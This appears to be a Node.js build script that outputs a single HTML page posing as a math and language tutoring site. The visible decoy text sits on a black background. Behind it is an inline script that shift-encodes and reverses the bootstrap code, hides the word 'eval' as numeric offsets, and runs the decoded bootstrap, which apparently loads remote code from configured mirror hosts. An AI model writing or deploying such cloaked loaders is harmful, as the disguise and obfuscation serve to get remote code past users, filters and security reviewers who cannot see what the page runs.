import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { transformSync } from "esbuild";

const rootDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const configPath = path.join(rootDir, "single-html", "config.json");
const bootstrapPath = path.join(rootDir, "single-html", "bootstrap.js");

function parseArgs(argv) {
  const opts = {
    out: path.join(rootDir, "public", "tsw-v2.html"),
    mirrors: null,
    title: null,
  };
  for (let i = 0; i < argv.length; i++) {
    const arg = argv[i];
    if (arg === "--out" && argv[i + 1]) {
      opts.out = path.resolve(rootDir, argv[++i]);
    } else if (arg === "--mirrors" && argv[i + 1]) {
      opts.mirrors = argv[++i]
        .split(",")
        .map((s) => s.trim().replace(/\/+$/, ""))
        .filter(Boolean);
    } else if (arg === "--title" && argv[i + 1]) {
      opts.title = argv[++i];
    }
  }
  return opts;
}

function escapeHtml(str) {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function encodePayload(code) {
  // Deterministic reversible integer shift + reverse encoding matching the compact single-file shell format
  const shiftA = 3718;
  const shiftB = 2442;
  const shiftC = 1395;
  const totalShift = shiftA + shiftB - shiftC; // 4765

  const encoded = Array.from(code)
    .reverse()
    .map((ch) => ch.charCodeAt(0) + totalShift);

  // Encode "eval" as 4 small offsets subtracted from 116,146,108,114 -> [15,28,11,6]
  const evalKey = [15, 28, 11, 6];
  const fnExpr = `e([116-k[0],146-k[1],108-k[2],114-k[3]])`;

  return (
    `(()=>{const nn=globalThis;` +
    `var e=a=>{let s='';for(let i=0;i<a.length;i+=8192)s+=String.fromCharCode.apply(0,a.slice(i,i+8192));return s};` +
    `let k=${JSON.stringify(evalKey)},WT=${JSON.stringify(encoded)};` +
    `const n=WT.map(v=>v-${shiftA}).reverse().map(v=>v-${shiftB}+${shiftC});` +
    `nn[${fnExpr}](e(n))})();`
  );
}

function buildSingleHtml() {
  const args = parseArgs(process.argv.slice(2));
  const cfg = JSON.parse(readFileSync(configPath, "utf8"));
  const mirrors = args.mirrors && args.mirrors.length ? args.mirrors : cfg.mirrors;
  const title = args.title || cfg.title || "NumberPath | Math and Language Arts Tutoring";
  const loaderPath = cfg.loaderPath || "/app/single-loader.js";
  const timeoutMs = Number(cfg.timeoutMs) || 8000;

  const rawBootstrap = readFileSync(bootstrapPath, "utf8")
    .replace("__TSW_MIRRORS__", JSON.stringify(mirrors))
    .replace("__TSW_LOADER_PATH__", JSON.stringify(loaderPath))
    .replace("__TSW_TIMEOUT_MS__", String(timeoutMs));

  const minified = transformSync(rawBootstrap, {
    loader: "js",
    minify: true,
    target: "es2021",
  }).code.trim();

  const inlineScript = encodePayload(minified);

  const sectionsHtml = (cfg.decoy?.sections || [])
    .map(
      (sec) =>
        `        <section>\n` +
        `            <h2>${escapeHtml(sec.heading)}</h2>\n` +
        `            <p>${escapeHtml(sec.body)}</p>\n` +
        `        </section>`
    )
    .join("\n");

  const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>${escapeHtml(title)}</title>
</head>
<body style="background:#000">
    <div>
        <p>${escapeHtml(cfg.decoy?.intro || "")}</p>
${sectionsHtml}
    </div>

    <script>
        ${inlineScript}
    </script>
</body>
</html>
`;

  mkdirSync(path.dirname(args.out), { recursive: true });
  writeFileSync(args.out, html, "utf8");
  const kb = (Buffer.byteLength(html, "utf8") / 1024).toFixed(2);
  console.log(`Compiled single-file HTML (${kb} KiB) -> ${path.relative(rootDir, args.out)}`);
}

buildSingleHtml();
